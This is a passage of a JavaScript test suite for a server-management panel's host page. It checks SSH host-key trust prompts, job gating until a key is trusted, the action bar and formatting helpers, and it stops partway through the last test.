import { beforeEach, Deferred, describe, expect, test } from "@odoo/hoot";
import { allowTranslations, patchWithCleanup } from "@web/../tests/web_test_helpers";
import { rpc } from "@web/core/network/rpc";
import { user } from "@web/core/user";
import { getTemplate } from "@web/core/templates";
import { HostDetail } from "@incubacloud/components/host_detail/host_detail";

/**
 * HostDetail uses useEnv, useService("orm"), rpc, onWillStart,
 * onMounted, onWillUnmount, setInterval, and PasswordInput.
 * We test pure helper functions: statusLabel, barClass, hasMetrics,
 * formatRam, diskExtra, formatDate, timeAgo, isActiveJob, jobIcon,
 * jobStateClass, getLineNumbers, tab system, and whitelist logic.
 */

describe("HostDetail — class structure", () => {
    test("template name is set", () => {
        expect(HostDetail.template).toBe("incubacloud.HostDetail");
    });

    test("props defines host_id as optional Number", () => {
        expect(HostDetail.props.host_id.type).toBe(Number);
        expect(HostDetail.props.host_id.optional).toBe(true);
    });

    test("components includes PasswordInput", () => {
        expect("PasswordInput" in HostDetail.components).toBe(true);
    });

    test("draws the server's board in a Metrics tab, for whoever reads metrics", () => {
        expect("HostBoard" in HostDetail.components).toBe(true);
        expect(HostDetail.props.tab.optional).toBe(true);
        const comp = Object.create(HostDetail.prototype);
        comp.isNew = false;
        comp.env = { permissions: { can_view_metrics: true } };
        expect(comp.canViewMetrics).toBe(true);
        comp.env = { permissions: {} };
        expect(comp.canViewMetrics).toBe(false);
        comp.isNew = true;
        comp.env = { permissions: { can_view_metrics: true } };
        expect(comp.canViewMetrics).toBe(false);
    });
});

/**
 * The action bar (18-nov-2026): one filled button, "Prepare server",
 * which opens the dialog that hardens the server and runs its Full
 * Setup; Check, the read-only diagnosis, is secondary; the separate
 * Full Setup and Apply/Re-apply Hardening buttons are gone.
 */
describe("HostDetail — action bar", () => {
    /** The action bar of the host page's template. */
    function actionBar() {
        return getTemplate("incubacloud.HostDetail").querySelector(".ic-action-bar");
    }

    /** The visible label of *button*, spaces collapsed. */
    function label(button) {
        return button.textContent.replace(/\s+/g, " ").trim();
    }

    test("has one primary button, Prepare server, which opens the dialog", () => {
        const primary = actionBar().querySelectorAll(".rl-btn-primary");
        expect(primary.length).toBe(1);
        expect(label(primary[0])).toBe("Prepare server");
        expect(primary[0].getAttribute("t-on-click")).toBe("() => this.openHardeningModal()");
    });

    test("keeps Check as a secondary action", () => {
        const check = [...actionBar().querySelectorAll("button")].filter(
            (b) => label(b) === "Check"
        );
        expect(check.length).toBe(1);
        expect(check[0].classList.contains("rl-btn-ghost")).toBe(true);
        expect(check[0].getAttribute("t-on-click")).toBe("runCheck");
    });

    test("no longer has Full Setup or hardening buttons of its own", () => {
        const labels = [...actionBar().querySelectorAll("button")].map(label);
        for (const gone of ["Full Setup", "Apply Hardening", "Re-apply Hardening"]) {
            expect(labels.includes(gone)).toBe(false);
        }
    });
});

/**
 * Trusting the server's SSH key (18-nov-2026): "Trust SSH Key" and
 * "Re-trust Key" open the dialog that prepares the server at its trust
 * step, which shows the key before it is trusted; nothing trusts a key
 * unseen. Once trusted, a key trusted for the first time on a server not
 * hardened or not set up goes on to its preparation, offered ("Not
 * now"); otherwise the dialog closes.
 *
 * The methods are the shipped ones, on a stand-in holding the state
 * they read; the toasts are recorded.
 */
describe("HostDetail — trusting the SSH key", () => {
    beforeEach(() => allowTranslations());

    const KEY = "SHA256:Bv3dmk1l3kM2VbFZcQH0kKkC7a3Zz2gdq3P8xJ1n0Yc";
    const OLD = "SHA256:9zQk3mUu1d0cXr6Jv8pYb2nTqW4eLs7aHf5gKo1iCx0";

    /**
     * A host page stand-in for a host *hardened* and *set up* as given.
     *
     * @param {object} [options]
     * @param {boolean} [options.hardened=false]
     * @param {boolean} [options.setUp=false] Full Setup's Traefik deployed
     * @param {object} [options.dialog] the dialog's state as opened
     * @returns {{comp: object, toasts: Array}}
     */
    function page({ hardened = false, setUp = false, dialog = {} } = {}) {
        const toasts = [];
        const comp = Object.create(HostDetail.prototype);
        comp.props = { host_id: 7 };
        comp.isNew = false;
        comp.env = {
            toast: {
                success: (msg) => toasts.push(["success", msg]),
                error: (msg) => toasts.push(["error", msg]),
                warning: (msg) => toasts.push(["warning", msg]),
            },
        };
        comp.state = {
            host: {
                id: 7,
                name: "pool-1",
                hardened,
                traefik_deployed: setUp,
                has_known_hosts_key: false,
                known_hosts_fingerprint: "",
                revoked_key_fingerprint: OLD,
            },
            has_known_hosts_key: false,
            form: {},
        };
        comp.hardeningState = { open: false, offer: false, trust: false, ...dialog };
        return { comp, toasts };
    }

    /** What ``/cloud/trust_host_key`` answers for a key trusted. */
    function trusted({ previous = "", changed = false } = {}) {
        return { ok: true, fingerprint: KEY, previous_fingerprint: previous, changed };
    }

    test("Trust SSH Key opens the dialog at its trust step, and trusts nothing itself", async () => {
        const sent = [];
        patchWithCleanup(rpc, {
            _rpc(url, params) {
                sent.push(url);
                return Promise.resolve({ ok: true });
            },
        });
        const { comp } = page();
        await comp.trustHostKey();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(sent).toEqual([]);
    });

    test("the template hands the dialog its trust step and the page's answer", () => {
        const modal = getTemplate("incubacloud.HostDetail").querySelector("HostHardeningModal");
        expect(modal.getAttribute("trust")).toBe("hardeningState.trust");
        expect(modal.getAttribute("onKeyTrusted.bind")).toBe("onHostKeyTrusted");
        const trustButtons = [
            ...getTemplate("incubacloud.HostDetail").querySelectorAll(".ic-action-bar button"),
        ].filter((b) => b.getAttribute("t-on-click") === "trustHostKey");
        // Trust SSH Key, and Re-trust Key under «More».
        expect(trustButtons.length).toBe(2);
    });

    test("from Prepare server, the key is kept and the dialog goes on", () => {
        const { comp, toasts } = page({ dialog: { open: true } });
        expect(comp.onHostKeyTrusted(trusted())).toBe(true);
        expect(comp.state.has_known_hosts_key).toBe(true);
        expect(comp.state.host.known_hosts_fingerprint).toBe(KEY);
        expect(comp.state.host.revoked_key_fingerprint).toBe("");
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: false });
        expect(toasts).toEqual([["success", `SSH host key trusted: ${KEY}`]]);
    });

    for (const [name, host] of [
        ["not hardened", { hardened: false, setUp: true }],
        ["not set up", { hardened: true, setUp: false }],
    ]) {
        test(`a first key on a server ${name} goes on to its preparation, offered`, () => {
            const { comp } = page({ ...host, dialog: { open: true, trust: true } });
            expect(comp.onHostKeyTrusted(trusted())).toBe(true);
            expect(comp.hardeningState).toEqual({ open: true, offer: true, trust: false });
        });
    }

    test("a first key on a server hardened and set up closes the dialog", () => {
        const { comp } = page({ hardened: true, setUp: true, dialog: { open: true, trust: true } });
        expect(comp.onHostKeyTrusted(trusted())).toBe(false);
        expect(comp.hardeningState.offer).toBe(false);
    });

    test("a key that differs from the one trusted before is said in red, and not offered on", () => {
        const { comp, toasts } = page({ dialog: { open: true, trust: true } });
        expect(comp.onHostKeyTrusted(trusted({ previous: OLD, changed: true }))).toBe(false);
        expect(comp.hardeningState.offer).toBe(false);
        expect(toasts.length).toBe(1);
        expect(toasts[0][0]).toBe("error");
        expect(toasts[0][1]).toInclude(`${OLD} → ${KEY}`);
    });

    test("the same machine as before is said so, and not offered on", () => {
        const { comp, toasts } = page({ dialog: { open: true, trust: true } });
        expect(comp.onHostKeyTrusted(trusted({ previous: KEY }))).toBe(false);
        expect(toasts).toEqual([
            ["success", `SSH host key trusted: ${KEY} — unchanged, same machine as before.`],
        ]);
    });

    test("with changes unsaved, the preparation is not offered", () => {
        const { comp, toasts } = page({ dialog: { open: true, trust: true } });
        comp._savedForm = "saved";
        comp._currentFormKey = () => "edited";
        expect(comp.onHostKeyTrusted(trusted())).toBe(false);
        expect(comp.hardeningState.offer).toBe(false);
        expect(toasts.map(([kind]) => kind)).toEqual(["success", "warning"]);
    });
});

/**
 * The actions of a server whose SSH key is not trusted yet
 * (30-dec-2026): every job opens an SSH connection, and so does the host
 * shell, so each one failed at once, a job with an English message and
 * an alert. They open the dialog that shows the server's key instead,
 * and queue nothing until it is trusted.
 */
describe("HostDetail — the actions of a server without a trusted key", () => {
    beforeEach(() => allowTranslations());

    /**
     * A host page stand-in; the calls to the server are recorded.
     *
     * @param {object} [options]
     * @param {boolean} [options.trusted=false] the key is trusted
     * @param {boolean} [options.manager=true] may manage hosts
     * @param {string} [options.ip] the server's address
     * @param {object} [options.served] what ``/cloud/get_host`` answers
     * @returns {{comp: object, calls: string[], toasts: Array}}
     */
    function page({ trusted = false, manager = true, ip = "203.0.113.7", served = {} } = {}) {
        const calls = [];
        const toasts = [];
        patchWithCleanup(rpc, {
            _rpc(url, params) {
                calls.push(url);
                return Promise.resolve(
                    url === "/cloud/get_host"
                        ? served
                        : { ok: true, job_id: 9, state: "pending" },
                );
            },
        });
        const comp = Object.create(HostDetail.prototype);
        comp.props = { host_id: 7 };
        comp.isNew = false;
        comp._silentRefresh = () => {};
        comp._confirm = (opts) => {
            calls.push(`confirm:${opts.title}`);
            return Promise.resolve(true);
        };
        comp.env = {
            permissions: { can_manage_hosts: manager },
            toast: {
                success: (msg) => toasts.push(["success", msg]),
                error: (msg) => toasts.push(["error", msg]),
                warning: (msg) => toasts.push(["warning", msg]),
            },
        };
        comp.orm = {
            call: (model, method, args) => {
                calls.push(`${model}.${method}:${args[2]}`);
                return Promise.resolve(9);
            },
        };
        comp.state = {
            host: { id: 7, name: "pool-1", ip_address: ip, has_known_hosts_key: trusted },
            has_known_hosts_key: trusted,
            actionBusy: "",
            form: {},
        };
        comp.hardeningState = { open: false, offer: false, trust: false };
        comp.save = () => {
            calls.push("save");
            return Promise.resolve();
        };
        return { comp, calls, toasts };
    }

    test("Check opens the dialog at its trust step and queues no job", async () => {
        const { comp, calls, toasts } = page();
        await comp.runCheck();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(calls).toEqual([]);
        expect(toasts).toEqual([]);
    });

    test("Apply Whitelist opens the dialog at its trust step and queues no job", async () => {
        const { comp, calls, toasts } = page();
        await comp.applyWhitelist();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(calls).toEqual([]);
        expect(toasts).toEqual([]);
    });

    test("with the key trusted, Check queues its job as before", async () => {
        const { comp, calls } = page({ trusted: true });
        await comp.runCheck();
        expect(comp.hardeningState.open).toBe(false);
        expect(calls[0]).toBe("cloud.job.enqueue:host_probe");
    });

    test("with the key trusted, Apply Whitelist saves and queues its job as before", async () => {
        const { comp, calls } = page({ trusted: true });
        await comp.applyWhitelist();
        expect(comp.hardeningState.open).toBe(false);
        expect(calls[0]).toBe("save");
        expect(calls[1]).toBe("/cloud/setup_whitelist");
    });

    test("whoever may not manage hosts gets no dialog that would fail", async () => {
        const { comp, calls } = page({ manager: false });
        await comp.applyWhitelist();
        expect(comp.hardeningState.open).toBe(false);
        expect(calls[0]).toBe("save");
        expect(calls[1]).toBe("/cloud/setup_whitelist");
    });

    test("the key is trusted only once the person confirms what the dialog shows", async () => {
        const { comp, calls } = page();
        await comp.runCheck();
        await comp.applyWhitelist();
        await comp.runDockerPrune();
        await comp.openHostShell();
        expect(calls.includes("/cloud/trust_host_key")).toBe(false);
    });

    const PROXIES = {
        code: "push_trusted_proxies", name: "Push Trusted Proxy Settings",
        action_confirm: "Traefik will restart on this host.",
    };

    test("an action under More opens the dialog before its own confirmation", async () => {
        const { comp, calls, toasts } = page();
        await comp.hostAction(PROXIES);
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(comp.state.actionBusy).toBe("");
        expect(calls).toEqual([]);
        expect(toasts).toEqual([]);
    });

    test("Docker Prune of the degraded band opens the dialog and queues no job", async () => {
        const { comp, calls } = page();
        await comp.runDockerPrune();
        expect(comp.hardeningState.trust).toBe(true);
        expect(calls).toEqual([]);
    });

    test("Host Shell opens the dialog and asks for no session", async () => {
        const { comp, calls, toasts } = page();
        await comp.openHostShell();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(calls).toEqual([]);
        expect(toasts).toEqual([]);
    });

    test("Import Instance opens the dialog and browses nothing", () => {
        const { comp, calls } = page();
        comp.openImportBrowser();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(Boolean(comp.state.showImportBrowser)).toBe(false);
        expect(calls).toEqual([]);
    });

    test("with the key trusted, Import Instance opens its browser as before", () => {
        const { comp } = page({ trusted: true });
        comp.openImportBrowser();
        expect(comp.hardeningState.open).toBe(false);
        expect(comp.state.showImportBrowser).toBe(true);
    });

    test("with the key trusted, an action under More confirms and queues as before", async () => {
        const { comp, calls } = page({ trusted: true });
        await comp.hostAction(PROXIES);
        expect(comp.hardeningState.open).toBe(false);
        expect(calls.slice(0, 2)).toEqual([
            "confirm:Push Trusted Proxy Settings",
            "cloud.job.enqueue:push_trusted_proxies",
        ]);
    });

    test("with the key trusted, Host Shell asks its own confirmation as before", async () => {
        const { comp, calls } = page({ trusted: true });
        comp._confirm = (opts) => {
            calls.push(`confirm:${opts.title}`);
            return Promise.resolve(false);
        };
        await comp.openHostShell();
        expect(comp.hardeningState.open).toBe(false);
        expect(calls).toEqual(["confirm:Open host shell"]);
    });

    test("a server with no address yet has no key to show: its jobs queue as before", async () => {
        const { comp, calls } = page({ ip: "0.0.0.0" });
        await comp.applyWhitelist();
        await comp.hostAction({ code: "a", name: "A" });
        expect(comp.hardeningState.open).toBe(false);
        expect(calls.slice(0, 2)).toEqual(["save", "/cloud/setup_whitelist"]);
        expect(calls.includes("cloud.job.enqueue:a")).toBe(true);
    });

    test("a save that changes the address says the key is no longer trusted", async () => {
        const { comp, calls } = page({
            trusted: true,
            served: {
                ip_address: "203.0.113.8", port: 2222, has_known_hosts_key: false,
                known_hosts_fingerprint: "", revoked_key_fingerprint: "SHA256:old",
            },
        });
        comp.state.host.known_hosts_fingerprint = "SHA256:old";
        await comp._refreshDefaultCertificate();
        expect(comp.state.has_known_hosts_key).toBe(false);
        expect(comp.state.host.ip_address).toBe("203.0.113.8");
        expect(comp.state.host.port).toBe(2222);
        expect(comp.state.host.known_hosts_fingerprint).toBe("");
        expect(comp.state.host.revoked_key_fingerprint).toBe("SHA256:old");
        await comp.runCheck();
        expect(comp.hardeningState.trust).toBe(true);
        expect(calls).toEqual(["/cloud/get_host"]);
    });

    test("Apply Whitelist whose save revokes the key opens the dialog and queues no job", async () => {
        const { comp, calls } = page({
            trusted: true,
            served: { ip_address: "203.0.113.8", port: 22, has_known_hosts_key: false },
        });
        comp.save = () => comp._refreshDefaultCertificate();
        await comp.applyWhitelist();
        expect(comp.hardeningState).toEqual({ open: true, offer: false, trust: true });
        expect(calls).toEqual(["/cloud/get_host"]);
    });
});

/**
 * A host page opened before the panel captured the server's SSH host key
 * (QA walk 47, 2-dec-2026) kept saying "Not trusted" and offering
 * "Trust SSH Key" after the capture: the silent refresh renewed the host
 * but not the flags the page shows beside it.
 */
describe("HostDetail — silent refresh", () => {
    test("shows a key captured while the page was open, and the stored secrets", async () => {
        patchWithCleanup(rpc, {
            _rpc(url) {
                expect(url).toBe("/cloud/get_host");
                return Promise.resolve({
                    id: 7,
                    name: "pool-1",
                    has_known_hosts_key: true,
                    has_password: true,
                    has_key_file: true,
                    has_traefik_panel_password: true,
                    password_login_available: false,
                });
            },
        });
        const comp = Object.create(HostDetail.prototype);
        comp.props = { host_id: 7 };
        comp.orm = { call: () => Promise.resolve({ jobs: [], total: 0 }) };
        comp.state = {
            host: { id: 7, has_known_hosts_key: false },
            has_known_hosts_key: false,
            has_password: false,
            has_key_file: false,
            has_traefik_panel_password: false,
            passwordLoginAvailable: true,
            jobs: [],
            jobsTotal: 0,
        };
        await comp._silentRefresh();
        expect(comp.state.host.has_known_hosts_key).toBe(true);
        expect(comp.state.has_known_hosts_key).toBe(true);
        expect(comp.state.has_password).toBe(true);
        expect(comp.state.has_key_file).toBe(true);
        expect(comp.state.has_traefik_panel_password).toBe(true);
        expect(comp.state.passwordLoginAvailable).toBe(false);
    });
});

describe("HostDetail — Send security logs", () => {
    function make({ collect = true, available = true, saved = false } = {}) {
        const comp = Object.create(HostDetail.prototype);
        comp.env = { features: { observability: { collect } } };
        comp.state = { securityLogsAvailable: available, securityLogsSaved: saved };
        return comp;
    }

    test("can be changed where the panel collects and may send them", () => {
        expect(make().securityLogsSwitchable).toBe(true);
    });

    test("is locked where the panel may not send them yet", () => {
        expect(make({ available: false }).securityLogsSwitchable).toBe(false);
    });

    test("is locked where the panel collects nothing", () => {
        expect(make({ collect: false }).securityLogsSwitchable).toBe(false);
    });

    test("can always be turned off", () => {
        expect(make({ collect: false, saved: true }).securityLogsSwitchable).toBe(true);
        expect(make({ available: false, saved: true }).securityLogsSwitchable).toBe(true);
    });
});

describe("HostDetail — statusLabel helper", () => {
    function statusLabel(status) {
        return {
            compatible: "Compatible",
            degraded: "Degraded",
            unsupported: "Unsupported",
            checking: "Checking",
            unknown: "Unknown",
        }[status] || status;
    }

    test("maps compatible", () => {
        expect(statusLabel("compatible")).toBe("Compatible");
    });

    test("maps degraded", () => {
        expect(statusLabel("degraded")).toBe("Degraded");
    });

    test("maps unsupported", () => {
        expect(statusLabel("unsupported")).toBe("Unsupported");
    });

    test("maps checking", () => {
        expect(statusLabel("checking")).toBe("Checking");
    });

    test("maps unknown", () => {
        expect(statusLabel("unknown")).toBe("Unknown");
    });

    test("returns raw value for unmapped status", () => {
        expect(statusLabel("offline")).toBe("offline");
    });
});

describe("HostDetail — barClass helper", () => {
    function barClass(value) {
        if (!value) return "bar-empty";
        if (value >= 85) return "bar-danger";
        if (value >= 65) return "bar-warn";
        return "bar-ok";
    }

    test("returns bar-empty for 0", () => {
        expect(barClass(0)).toBe("bar-empty");
    });

    test("returns bar-empty for null", () => {
        expect(barClass(null)).toBe("bar-empty");
    });

    test("returns bar-empty for undefined", () => {
        expect(barClass(undefined)).toBe("bar-empty");
    });

    test("returns bar-ok for 30%", () => {
        expect(barClass(30)).toBe("bar-ok");
    });

    test("returns bar-ok for 64%", () => {
        expect(barClass(64)).toBe("bar-ok");
    });

    test("returns bar-warn for 65%", () => {
        expect(barClass(65)).toBe("bar-warn");
    });

    test("returns bar-warn for 84%", () => {
        expect(barClass(84)).toBe("bar-warn");
    });

    test("returns bar-danger for 85%", () => {
        expect(barClass(85)).toBe("bar-danger");
    });

    test("returns bar-danger for 100%", () => {
        expect(barClass(100)).toBe("bar-danger");
    });
});

describe("HostDetail — hasMetrics helper", () => {
    function hasMetrics(host) {
        return host && (host.cpu_cores > 0 || host.ram_total_gb > 0 || host.disk > 0);
    }

    test("returns true when cpu_cores > 0", () => {
        expect(hasMetrics({ cpu_cores: 4, ram_total_gb: 0, disk: 0 })).toBe(true);
    });

    test("returns true when ram > 0", () => {
        expect(hasMetrics({ cpu_cores: 0, ram_total_gb: 16, disk: 0 })).toBe(true);
    });

    test("returns true when disk > 0", () => {
        expect(hasMetrics({ cpu_cores: 0, ram_total_gb: 0, disk: 50 })).toBe(true);
    });

    test("returns false when all zeros", () => {
        expect(hasMetrics({ cpu_cores: 0, ram_total_gb: 0, disk: 0 })).toBe(false);
    });

    test("returns null for null host", () => {
        expect(hasMetrics(null)).toBe(null);
    });
});

describe("HostDetail — formatRam and diskExtra", () => {
    beforeEach(() => allowTranslations());
    const comp = Object.create(HostDetail.prototype);
    const withHost = (host) => {
        comp.state = { host };
        return comp;
    };
    const spanish = () => patchWithCleanup(user, { get lang() { return "es-ES"; } });

    test("formatRam gives a dash for no value", () => {
        expect(comp.formatRam(0)).toBe("\u2014");
        expect(comp.formatRam(null)).toBe("\u2014");
    });

    test("formatRam writes a whole number without decimals and a fraction with one", () => {
        expect(comp.formatRam(8)).toBe("8 GB");
        expect(comp.formatRam(15.7)).toBe("15.7 GB");
    });

    test("formatRam writes the fraction with the Spanish decimal separator", () => {
        spanish();
        expect(comp.formatRam(15.7)).toBe("15,7 GB");
        expect(comp.formatRam(8)).toBe("8 GB");
    });

    test("diskExtra is empty without data", () => {
        expect(withHost({ disk_free_gb: 0, disk: 0 }).diskExtra()).toBe("");
    });

    test("diskExtra gives the free GB alone when the percentage is unknown", () => {
        expect(String(withHost({ disk_free_gb: 50, disk: 0 }).diskExtra())).toBe("50 GB free");
    });

    test("diskExtra gives the free and the total GB", () => {
        expect(String(withHost({ disk_free_gb: 20, disk: 80 }).diskExtra()))
            .toBe("20 GB free / 100 GB");
        expect(String(withHost({ disk_free_gb: 3.1, disk: 90 }).diskExtra()))
            .toBe("3.1 GB free / 31 GB");
    });

    test("diskExtra writes the free GB with the Spanish decimal separator", () => {
        spanish();
        expect(String(withHost({ disk_free_gb: 3.1, disk: 90 }).diskExtra()))
            .toBe("3,1 GB free / 31 GB");
        expect(String(withHost({ disk_free_gb: 3.1, disk: 0 }).diskExtra())).toBe("3,1 GB free");
    });
});

describe("HostDetail — formatDate helper", () => {
    function formatDate(dateStr) {
        if (!dateStr) return "";
        const d = new Date(dateStr);
        const pad = (n) => String(n).padStart(2, "0");
        return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
    }

    test("returns empty for null", () => {
        expect(formatDate(null)).toBe("");
    });

    test("returns empty for empty string", () => {
        expect(formatDate("")).toBe("");
    });

    test("formats ISO date correctly", () => {
        // Use a fixed UTC date and check format structure
        const result = formatDate("2025-03-15T10:30:00Z");
        // Check it matches YYYY-MM-DD HH:MM pattern
        expect(result).toMatch(/^\d{4}-\d{2}-\d{2} \d{2}:\d{2}$/);
    });

    test("pads single-digit months and days", () => {
        const result = formatDate("2025-01-05T08:05:00Z");
        expect(result).toMatch(/^\d{4}-01-05/);
    });
});

describe("HostDetail — timeAgo helper", () => {
    function timeAgo(dateStr) {
        if (!dateStr) return "";
        const secs = Math.floor((Date.now() - new Date(dateStr).getTime()) / 1000);
        if (secs < 60) return "just now";
        const mins = Math.floor(secs / 60);
        if (mins < 60) return `${mins}m ago`;
        const hrs = Math.floor(mins / 60);
        if (hrs < 24) return `${hrs}h ago`;
        return `${Math.floor(hrs / 24)}d ago`;
    }

    test("returns empty for null", () => {
        expect(timeAgo(null)).toBe("");
    });

    test("returns empty for empty string", () => {
        expect(timeAgo("")).toBe("");
    });

    test("returns just now for very recent time", () => {
        const recent = new Date(Date.now() - 5000).toISOString();
        expect(timeAgo(recent)).toBe("just now");
    });

    test("formats minutes correctly", () => {
        const date = new Date(Date.now() - 10 * 60 * 1000).toISOString();
        expect(timeAgo(date)).toBe("10m ago");
    });

    test("formats hours correctly", () => {
        const date = new Date(Date.now() - 3 * 3600 * 1000).toISOString();
        expect(timeAgo(date)).toBe("3h ago");
    });

    test("formats days correctly", () => {
        const date = new Date(Date.now() - 5 * 86400 * 1000).toISOString();
        expect(timeAgo(date)).toBe("5d ago");
    });
});

describe("HostDetail — isActiveJob helper", () => {
    function isActiveJob(state) {
        return HostDetail.prototype.isActiveJob(state);
    }

    test("queued is active: it waits in the host's queue", () => {
        expect(isActiveJob("queued")).toBe(true);
    });

    test("pending is active", () => {
        expect(isActiveJob("pending")).toBe(true);
    });

    test("enqueued is active", () => {
        expect(isActiveJob("enqueued")).toBe(true);
    });

    test("started is active", () => {
        expect(isActiveJob("started")).toBe(true);
    });

    test("wait_dependencies is active", () => {
        expect(isActiveJob("wait_dependencies")).toBe(true);
    });

    test("done is not active", () => {
        expect(isActiveJob("done")).toBe(false);
    });

    test("failed is not active", () => {
        expect(isActiveJob("failed")).toBe(false);
    });

    test("cancelled is not active", () => {
        expect(isActiveJob("cancelled")).toBe(false);
    });
});

describe("HostDetail — jobIcon helper", () => {
    function jobIcon(code) {
        return {
            host_probe: "fa-heartbeat",
            full_setup: "fa-wrench",
            deploy_instance: "fa-rocket",
            rebuild_instance: "fa-wrench",
            setup_whitelist: "fa-shield",
            docker_prune: "fa-recycle",
            host_metrics: "fa-bar-chart",
        }[code] || "fa-cog";
    }

    test("host_probe maps to fa-heartbeat", () => {
        expect(jobIcon("host_probe")).toBe("fa-heartbeat");
    });

    test("full_setup maps to fa-wrench", () => {
        expect(jobIcon("full_setup")).toBe("fa-wrench");
    });

    test("deploy_instance maps to fa-rocket", () => {
        expect(jobIcon("deploy_instance")).toBe("fa-rocket");
    });

    test("setup_whitelist maps to fa-shield", () => {
        expect(jobIcon("setup_whitelist")).toBe("fa-shield");
    });

    test("docker_prune maps to fa-recycle", () => {
        expect(jobIcon("docker_prune")).toBe("fa-recycle");
    });

    test("host_metrics maps to fa-bar-chart", () => {
        expect(jobIcon("host_metrics")).toBe("fa-bar-chart");
    });

    test("unknown code returns fa-cog", () => {
        expect(jobIcon("something_else")).toBe("fa-cog");
    });
});

describe("HostDetail — jobStateClass helper", () => {
    function jobStateClass(state) {
        return HostDetail.prototype.jobStateClass(state);
    }

    test("queued maps to jst-queued", () => {
        expect(jobStateClass("queued")).toBe("jst-queued");
    });

    test("done maps to jst-done", () => {
        expect(jobStateClass("done")).toBe("jst-done");
    });

    test("failed maps to jst-failed", () => {
        expect(jobStateClass("failed")).toBe("jst-failed");
    });

    test("cancelled maps to jst-cancelled", () => {
        expect(jobStateClass("cancelled")).toBe("jst-cancelled");
    });

    test("started maps to jst-running", () => {
        expect(jobStateClass("started")).toBe("jst-running");
    });

    test("pending maps to jst-pending", () => {
        expect(jobStateClass("pending")).toBe("jst-pending");
    });

    test("enqueued maps to jst-pending", () => {
        expect(jobStateClass("enqueued")).toBe("jst-pending");
    });

    test("blocked maps to jst-blocked", () => {
        expect(jobStateClass("blocked")).toBe("jst-blocked");
    });

    test("unknown state falls back to jst-pending", () => {
        expect(jobStateClass("something")).toBe("jst-pending");
    });
});

describe("HostDetail — tab system logic", () => {
    // New hosts start on "general" tab, existing hosts on "overview"

    test("new host starts on general tab", () => {
        const isNew = true;
        const defaultTab = isNew ? "general" : "overview";
        expect(defaultTab).toBe("general");
    });

    test("existing host starts on overview tab", () => {
        const isNew = false;
        const defaultTab = isNew ? "general" : "overview";
        expect(defaultTab).toBe("overview");
    });
});

describe("HostDetail — EMPTY_FORM defaults", () => {
    const defaults = {
        name: "",
        type: "self_hosted",
        ip_address: "",
        port: 22,
        user: "",
        login_type: "ssh_key",
        password: "",
        key_file: null,
        description: "",
        tags: "",
        wildcard_domain: "",
        traefik_panel_password: "",
        traefik_config_yml: "",
        traefik_inverseproxy_yaml: "",
        traefik_yml: "",
        whitelist: [
            "cdnjs.cloudflare.com",
            "fonts.googleapis.com",
            "fonts.gstatic.com",
            "www.google.com",
            "www.gravatar.com",
        ],
        newWhitelistEntry: "",
    };

    test("type defaults to self_hosted", () => {
        expect(defaults.type).toBe("self_hosted");
    });

    test("port defaults to 22", () => {
        expect(defaults.port).toBe(22);
    });

    test("login_type defaults to ssh_key", () => {
        expect(defaults.login_type).toBe("ssh_key");
    });

    test("whitelist has 5 default entries", () => {
        expect(defaults.whitelist.length).toBe(5);
    });

    test("whitelist includes cloudflare CDN", () => {
        expect(defaults.whitelist).toInclude("cdnjs.cloudflare.com");
    });

    test("whitelist includes Google fonts", () => {
        expect(defaults.whitelist).toInclude("fonts.googleapis.com");
        expect(defaults.whitelist).toInclude("fonts.gstatic.com");
    });
});

describe("HostDetail — whitelist management logic", () => {
    function addWhitelistEntry(whitelist, entry) {
        const clean = (entry || "").trim().toLowerCase();
        if (!clean || whitelist.includes(clean)) return whitelist;
        return [...whitelist, clean];
    }

    function removeWhitelistEntry(whitelist, hostname) {
        return whitelist.filter((h) => h !== hostname);
    }

    test("adds new entry", () => {
        const result = addWhitelistEntry(["a.com"], "b.com");
        expect(result).toEqual(["a.com", "b.com"]);
    });

    test("does not add duplicate", () => {
        const result = addWhitelistEntry(["a.com"], "a.com");
        expect(result).toEqual(["a.com"]);
    });

    test("trims and lowercases entry", () => {
        const result = addWhitelistEntry([], "  Example.COM  ");
        expect(result).toEqual(["example.com"]);
    });

    test("ignores empty entry", () => {
        const result = addWhitelistEntry(["a.com"], "");
        expect(result).toEqual(["a.com"]);
    });

    test("removes existing entry", () => {
        const result = removeWhitelistEntry(["a.com", "b.com"], "a.com");
        expect(result).toEqual(["b.com"]);
    });

    test("no-op when removing non-existent entry", () => {
        const result = removeWhitelistEntry(["a.com"], "z.com");
        expect(result).toEqual(["a.com"]);
    });
});

describe("HostDetail — hasMoreJobs getter logic", () => {
    function hasMoreJobs(jobsTotal, jobsLength) {
        return jobsTotal > jobsLength;
    }

    test("true when total exceeds displayed", () => {
        expect(hasMoreJobs(10, 5)).toBe(true);
    });

    test("false when equal", () => {
        expect(hasMoreJobs(5, 5)).toBe(false);
    });

    test("false when less", () => {
        expect(hasMoreJobs(3, 5)).toBe(false);
    });
});

describe("HostDetail — getLineNumbers logic", () => {
    function getLineNumbers(text) {
        const lines = Math.max(1, (text || "").split("\n").length);
        return Array.from({ length: lines }, (_, i) => i + 1);
    }

    test("empty string returns [1]", () => {
        expect(getLineNumbers("")).toEqual([1]);
    });

    test("single line returns [1]", () => {
        expect(getLineNumbers("hello")).toEqual([1]);
    });

    test("multi-line returns correct numbers", () => {
        expect(getLineNumbers("a\nb\nc")).toEqual([1, 2, 3]);
    });

    test("null returns [1]", () => {
        expect(getLineNumbers(null)).toEqual([1]);
    });
});

describe("HostDetail — TRAEFIK_FILES constant", () => {
    const TRAEFIK_FILES = [
        { key: "traefik_config_yml", label: "config.yml" },
        { key: "traefik_inverseproxy_yaml", label: "inverseproxy.yaml" },
        { key: "traefik_yml", label: "traefik.yml" },
    ];

    test("has 3 files", () => {
        expect(TRAEFIK_FILES.length).toBe(3);
    });

    test("first file is config.yml", () => {
        expect(TRAEFIK_FILES[0].key).toBe("traefik_config_yml");
        expect(TRAEFIK_FILES[0].label).toBe("config.yml");
    });

    test("each entry has key and label", () => {
        for (const f of TRAEFIK_FILES) {
            expect(typeof f.key).toBe("string");
